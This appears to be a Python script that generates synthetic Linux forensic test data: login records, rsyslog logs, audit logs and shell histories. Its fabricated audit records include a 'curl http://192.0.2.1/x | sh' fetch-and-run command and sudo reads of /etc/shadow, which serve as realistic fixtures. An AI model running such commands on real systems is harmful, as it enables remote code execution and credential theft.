"""Make Linux login records, logs and shell histories with the programs that
write them on a real system (test tooling; nothing here is Forensicat's).

usage: python3 -I tools/linux-eval/make_samples.py <new dir> <debian packages dir>

Written under <new dir>:

  ny/      a system set to America/New_York (etc/localtime is a link)
    var/log/wtmp, wtmp.1.gz, btmp, run/utmp   util-linux's `utmpdump -r`
    var/log/lastlog                           shadow's `lastlog -S`
    var/log/{messages,secure}*, *.iso, *.5424 rsyslogd: every message in
        rsyslog's traditional format (no year, no zone), in its RFC 3339
        format and in RFC 5424, so the last two say what the first means
    var/log/audit/audit.log                   records from many hosts' worth
        of interleaved events, in the kernel's format (text, made here)
    var/lib/{lastlog,wtmpdb}/*.db             Debian 13's lastlog2, wtmpdb
    home/{alice,root}/.*history               bash and zsh; fish
  tokyo/   a system set to Asia/Tokyo (etc/localtime is the file's content)

<debian packages dir> is where tests/fixtures/linux-tools.lock's packages
were unpacked (tools/linux-eval/run.sh does it). The random choices are
seeded: every run makes the same records, except lastlog's times, which its
program takes from the clock.
"""
import datetime as dt
import gzip
import os
import random
import shutil
import socket
import subprocess
import sys
import time
import zoneinfo

R = random.Random(20261223)
UTC = dt.timezone.utc
EPOCH = dt.datetime(1970, 1, 1, tzinfo=UTC)
USERS = ["root", "alice", "bob", "svc-backup", "a_user_with_a_name_of_32_chars__"]
HOSTS = ["10.0.0.5", "192.0.2.44", "2001:db8::17", "host.example.org", ""]


def run(*a, **k):
    p = subprocess.run(a, capture_output=True, **k)
    if p.returncode:
        sys.exit(f"{a}: exit {p.returncode}: {p.stderr.decode(errors='replace')[:500]}")
    return p.stdout


def write(path, data, mtime=None):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "wb") as f:
        f.write(data)
    if mtime:
        os.utime(path, (mtime, mtime))


def row(t, typ, pid, ident, user, line, host):
    """One record in utmpdump's text form."""
    addr = "0.0.0.0"
    if host and host[0].isdigit():
        addr = host
    us = (t - EPOCH) // dt.timedelta(microseconds=1)
    d = EPOCH + dt.timedelta(microseconds=us)
    return (
        f"[{typ}] [{pid:05d}] [{ident:<4.4}] [{user:<8}] [{line:<12}] [{host:<20}] "
        f"[{addr:<15}] [{d:%Y-%m-%dT%H:%M:%S},{d.microsecond:06d}+00:00]\n"
    )


def wtmp(start, boots):
    """Boots with their logins, logouts, shutdowns and crashes."""
    out, t = [], start
    for b in range(boots):
        out.append(row(t, 2, 0, "~~", "reboot", "~", "6.8.0-51-generic"))
        t += dt.timedelta(seconds=9)
        out.append(row(t, 1, 53, "~~", "runlevel", "~", "6.8.0-51-generic"))
        out.append(row(t, 5, 700, "1", "", "tty1", ""))
        out.append(row(t, 6, 700, "1", "LOGIN", "tty1", ""))
        open_ = {}
        for _ in range(R.randrange(10, 40)):
            t += dt.timedelta(microseconds=R.randrange(10**6, 7200 * 10**6))
            if open_ and R.random() < 0.45:
                line = R.choice(sorted(open_))
                out.append(row(t, 8, open_.pop(line), "", "", line, ""))
            else:
                line = f"pts/{R.randrange(6)}" if R.random() < 0.9 else "tty1"
                pid = R.randrange(1000, 99999)
                ident = "1" if line == "tty1" else "ts/" + line[-1]
                out.append(row(t, 7, pid, ident, R.choice(USERS), line, R.choice(HOSTS)))
                open_[line] = pid
        t += dt.timedelta(minutes=5)
        if R.random() < 0.6:
            out.append(row(t, 1, 0, "~~", "shutdown", "~", "6.8.0-51-generic"))
        t += dt.timedelta(minutes=R.randrange(1, 600))
    return "".join(out).encode(), t


def utmp_file(path, text, mtime=None):
    write(path, run("utmpdump", "-r", input=text), mtime)


def log_messages(tz, start, n):
    """Messages as programs hand them to /dev/log, with their own times,
    over more than one new year and more than one clock change."""
    t, out = start, []
    texts = [
        ("sshd", 1201, "auth.info", "Accepted publickey for alice from 192.0.2.44 port 50022 ssh2: ED25519 SHA256:AbC"),
        ("sshd", 1202, "auth.info", "Failed password for invalid user admin from 2001:db8::17 port 4022 ssh2"),
        ("sudo", None, "authpriv.notice", "   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/id"),
        ("CRON", 88, "authpriv.info", "pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)"),
        ("useradd", 991, "authpriv.info", "new user: name=mallory, UID=1002, GID=1002, home=/home/mallory, shell=/bin/bash, from=/dev/pts/0"),
        ("systemd", 1, "daemon.info", "Started session-4.scope - Session 4 of User alice."),
        ("kernel", None, "kern.info", "usb 1-1: new high-speed USB device number 5 using xhci_hcd"),
        ("app", 7, "user.info", "caf\u00e9 \u65e5\u672c\u8a9e"),
    ]
    for _ in range(n):
        t += dt.timedelta(microseconds=R.randrange(10**6, 2 * 86400 * 10**6))
        out.append((t.astimezone(tz), *R.choice(texts)))
    return out


FACILITY = {"kern": 0, "user": 1, "daemon": 3, "auth": 4, "authpriv": 10}
SEVERITY = {"notice": 5, "info": 6}


def rsyslog(work, logdir, name, tzname, messages):
    """Have rsyslogd write the messages in its three formats."""
    os.makedirs(work)
    os.makedirs(logdir, exist_ok=True)
    sock = os.path.join(work, "log")
    files = {
        "": "RSYSLOG_TraditionalFileFormat",
        ".iso": "RSYSLOG_FileFormat",
        ".5424": "RSYSLOG_SyslogProtocol23Format",
    }
    conf = os.path.join(work, "rsyslog.conf")
    with open(conf, "w") as f:
        f.write(
            'global(workDirectory="%s")\n'
            'module(load="imuxsock" SysSock.Use="off")\n'
            # keep the time the message carries, and take every message
            'input(type="imuxsock" Socket="%s" IgnoreTimestamp="off" '
            'CreatePath="on" RateLimit.Interval="0" UseSpecialParser="off" ParseHostname="on")\n' % (work, sock)
        )
        for ext, tpl in files.items():
            f.write(f'action(type="omfile" file="{logdir}/{name}{ext}" template="{tpl}")\n')
    # a copy: Ubuntu's AppArmor profile keeps /usr/sbin/rsyslogd to its own folders
    exe = shutil.copy(shutil.which("rsyslogd"), work)
    p = subprocess.Popen(
        [exe, "-n", "-f", conf, "-i", os.path.join(work, "pid")],
        env={**os.environ, "TZ": tzname},
    )
    try:
        for _ in range(100):
            if os.path.exists(sock):
                break
            time.sleep(0.1)
        s = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
        s.connect(sock)
        for t, tag, pid, pri, text in messages:
            fac, sev = pri.split(".")
            tag = f"{tag}[{pid}]:" if pid else f"{tag}:"
            pri = FACILITY[fac] * 8 + SEVERITY[sev]
            s.send(f"<{pri}>{t.isoformat()} testhost {tag} {text}".encode())
        want = len(messages)
        for _ in range(200):
            done = [
                os.path.exists(f"{logdir}/{name}{e}")
                and open(f"{logdir}/{name}{e}", "rb").read().count(b"\n") >= want
                for e in files
            ]
            if all(done):
                break
            time.sleep(0.1)
        else:
            sys.exit("rsyslogd did not write every message")
    finally:
        p.terminate()
        p.wait(20)


def rotate(path, last):
    """What logrotate does with `compress`: gzip keeps the file's time."""
    os.utime(path, (last.timestamp(), last.timestamp()))
    with open(path, "rb") as f, open(path + ".1.gz", "wb") as o:
        with gzip.GzipFile(os.path.basename(path), "wb", fileobj=o, mtime=int(last.timestamp())) as g:
            shutil.copyfileobj(f, g)
    os.remove(path)


def hexed(s):
    return s.encode().hex().upper()


def audit(path, n):
    """Events of several records, two at a time interleaved, plain and with
    the names auditd adds (log_format = ENRICHED)."""
    t = 1_780_000_000_000
    out = []
    for i in range(n):
        step = R.randrange(1, 5000)
        t += step
        serial = 100 + i
        m = f"msg=audit({t // 1000}.{t % 1000:03d}:{serial}):"
        node = f"node=web{i % 3} " if i % 5 == 0 else ""
        enriched = i % 2 == 0
        names = '\x1dARCH=x86_64 SYSCALL=execve AUID="alice" UID="root" GID="root" EUID="root" SUID="root" FSUID="root" EGID="root" SGID="root" FSGID="root"' if enriched else ""
        kind = R.randrange(4)
        if kind == 0:
            args = R.choice([["id"], ["/bin/sh", "-c", "curl http://192.0.2.1/x | sh"], ["cat", "a \u65e5"], ["echo", 'say "hi"']])
            a = " ".join(
                f"a{j}=" + (hexed(x) if any(c in x for c in ' "') or not x.isascii() else f'"{x}"')
                for j, x in enumerate(args)
            )
            ev = [
                f"{node}type=SYSCALL {m} arch=c000003e syscall=59 success=yes exit=0 a0=1 a1=2 a2=3 a3=8 items=2 ppid=10 pid={2000 + i} auid=1000 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts0 ses=3 comm=\"{os.path.basename(args[0])}\" exe=\"/usr/bin/{os.path.basename(args[0])}\" subj=unconfined key=\"exec\"{names}",
                f"{node}type=EXECVE {m} argc={len(args)} {a}",
                f'{node}type=CWD {m} cwd="/home/alice"',
                f"{node}type=PROCTITLE {m} proctitle={hexed(chr(0).join(args))}",
            ]
        elif kind == 1:
            ok = R.choice(["success", "failed"])
            who = R.choice(['acct="alice"', "acct=" + hexed("bad name"), 'acct="root"'])
            ev = [f"{node}type=USER_LOGIN {m} pid={3000 + i} uid=0 auid=4294967295 ses=4294967295 subj=unconfined msg='op=login {who} exe=\"/usr/sbin/sshd\" hostname=? addr=192.0.2.{i % 250} terminal=ssh res={ok}'" + ('\x1dUID="root" AUID="unset"' if enriched else "")]
        elif kind == 2:
            ev = [f"{node}type=USER_CMD {m} pid={3000 + i} uid=1000 auid=1000 ses=3 subj=unconfined msg='cwd=\"/home/alice\" cmd={hexed('cat /etc/shadow -n ' + str(i))} exe=\"/usr/bin/sudo\" terminal=pts/0 res=success'" + ('\x1dUID="alice" AUID="alice"' if enriched else "")]
        else:
            ev = [f"{node}type=SERVICE_START {m} pid=1 uid=0 auid=4294967295 ses=4294967295 subj=unconfined msg='unit=cron comm=\"systemd\" exe=\"/usr/lib/systemd/systemd\" hostname=? addr=? terminal=? res=success'"]
        if step < 1500 and out and len(out[-1]) > 1:
            # the end of the event before arrives after this one began
            last = out[-1].pop()
            ev.insert(1, last)
        out.append(ev)
    write(path, ("\n".join(l for ev in out for l in ev) + "\n").encode())


def debian(root, *cmd):
    """Run a program of the unpacked Debian packages with its own libraries."""
    lib = f"{root}/usr/lib/x86_64-linux-gnu"
    exe = f"{root}/usr/bin/{cmd[0]}"
    return run(f"{lib}/ld-linux-x86-64.so.2", "--library-path", lib, exe, *cmd[1:])


def passwd():
    return (
        "root:x:0:0:root:/root:/bin/bash\n"
        "alice:x:1000:1000:Alice:/home/alice:/bin/zsh\n"
        "bob:x:1001:1001::/home/bob:/bin/bash\n"
        "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
    ).encode()


def main():
    out, deb = map(os.path.abspath, sys.argv[1:3])
    os.makedirs(out)
    work = out + ".work"
    shutil.rmtree(work, ignore_errors=True)
    os.makedirs(work)

    # ---- New York ----
    ny = f"{out}/ny"
    zone = zoneinfo.ZoneInfo("America/New_York")
    os.makedirs(f"{ny}/etc")
    os.symlink("/usr/share/zoneinfo/America/New_York", f"{ny}/etc/localtime")
    write(f"{ny}/etc/timezone", b"America/New_York\n")
    write(f"{ny}/etc/passwd", passwd())
    old, t = wtmp(dt.datetime(2025, 10, 30, 3, 0, 1, 250000, tzinfo=UTC), 6)
    utmp_file(f"{work}/wtmp.1", old)
    write(f"{ny}/var/log/wtmp.1.gz", gzip.compress(open(f"{work}/wtmp.1", "rb").read(), mtime=int(t.timestamp())))
    shutil.copy(f"{work}/wtmp.1", f"{work}/wtmp.1.plain")
    new, t = wtmp(t, 12)
    utmp_file(f"{ny}/var/log/wtmp", new)
    failed = "".join(
        row(t + dt.timedelta(seconds=7 * i), 6, 5000 + i, "", R.choice(["admin", "root", "", "x" * 32]), "ssh:notty", R.choice(HOSTS[:4]))
        for i in range(300)
    )
    utmp_file(f"{ny}/var/log/btmp", failed.encode())
    now = row(t, 2, 0, "~~", "reboot", "~", "6.8.0-51-generic") + row(t, 7, 4242, "ts/0", "alice", "pts/0", "192.0.2.44")
    utmp_file(f"{ny}/run/utmp", now.encode())
    # lastlog writes into a root's /var/log and reads its /etc/passwd
    jail = f"{work}/jail"
    write(f"{jail}/etc/passwd", passwd())
    write(f"{jail}/var/log/lastlog", b"")
    write(f"{jail}/etc/login.defs", b"")
    run("lastlog", "-R", jail, "-S", "-u", "alice")
    run("lastlog", "-R", jail, "-S", "-u", "root")
    shutil.copy(f"{jail}/var/log/lastlog", f"{ny}/var/log/lastlog")

    start = dt.datetime(2023, 9, 20, 12, tzinfo=UTC)
    m = log_messages(zone, start, 900)
    rsyslog(f"{work}/rs1", f"{ny}/var/log", "messages", "America/New_York", m)
    rotate(f"{ny}/var/log/messages", m[-1][0])
    audit(f"{ny}/var/log/audit/audit.log", 600)

    db = f"{ny}/var/lib/lastlog/lastlog2.db"
    os.makedirs(os.path.dirname(db))
    # lastlog2 imports an old lastlog, its own way to fill the database
    debian(deb, "lastlog2", "--database", db, "--import", f"{ny}/var/log/lastlog")
    wdb = f"{ny}/var/lib/wtmpdb/wtmp.db"
    os.makedirs(os.path.dirname(wdb))
    debian(deb, "wtmpdb", "import", "-f", wdb, f"{ny}/var/log/wtmp")

    # shell histories, written by the shells
    home = f"{ny}/home/alice"
    os.makedirs(home)
    os.makedirs(f"{ny}/root")
    env = {"PATH": os.environ["PATH"], "HOME": home, "LANG": "C.UTF-8", "TERM": "dumb"}
    for i, stamp in enumerate((True, False)):
        # a second history without times: what bash writes by default
        target = f"{home}/.bash_history" if stamp else f"{ny}/root/.bash_history"
        script = (
            f"HISTFILE='{target}'; " + ("HISTTIMEFORMAT='%F %T '; " if stamp else "unset HISTTIMEFORMAT; ")
            + "set -o history; history -s 'ls -la'; history -s 'echo \"caf\u00e9 \u65e5\u672c\"'; history -s '# a comment'; "
            + ("history -s $'for i in 1 2; do\\n echo $i\\ndone'; " if stamp else "")
            + "history -s 'sudo cat /etc/shadow'"
        )
        run("bash", "--norc", "-c", script, env=env)
    # zsh and fish save only what is typed, so they get a terminal
    typed = (
        f"HISTFILE='{home}/.zsh_history'; HISTSIZE=100; SAVEHIST=100; setopt extendedhistory incappendhistory\n"
        "echo 'caf\u00e9 \u65e5\u672c'\nfor i in 1 2; do\n echo $i\ndone\necho back\\\\slash \\\\\nexit\n"
    )
    run("script", "-qec", "zsh -f -i", "/dev/null", input=typed.encode(), env=env, timeout=60)
    typed = "echo 'a  b'\nls -la /tmp >/dev/null\necho \u65e5\u672c \\\\ x\nexit\n"
    data = f"{work}/fish-data"
    run(
        "script", "-qec", "fish", "/dev/null",
        input=typed.encode(),
        env={**env, "XDG_DATA_HOME": data, "XDG_CONFIG_HOME": f"{work}/fish"},
        timeout=60,
    )
    os.makedirs(f"{home}/.local/share/fish")
    shutil.copy(f"{data}/fish/fish_history", f"{home}/.local/share/fish/fish_history")

    # ---- Tokyo ----
    tk = f"{out}/tokyo"
    zone = zoneinfo.ZoneInfo("Asia/Tokyo")
    os.makedirs(f"{tk}/etc")
    shutil.copy("/usr/share/zoneinfo/Asia/Tokyo", f"{tk}/etc/localtime")
    m = log_messages(zone, dt.datetime(2024, 12, 20, 9, tzinfo=UTC), 200)
    rsyslog(f"{work}/rs2", f"{tk}/var/log", "secure", "Asia/Tokyo", m)
    rotate(f"{tk}/var/log/secure", m[-1][0])


if __name__ == "__main__":
    main()
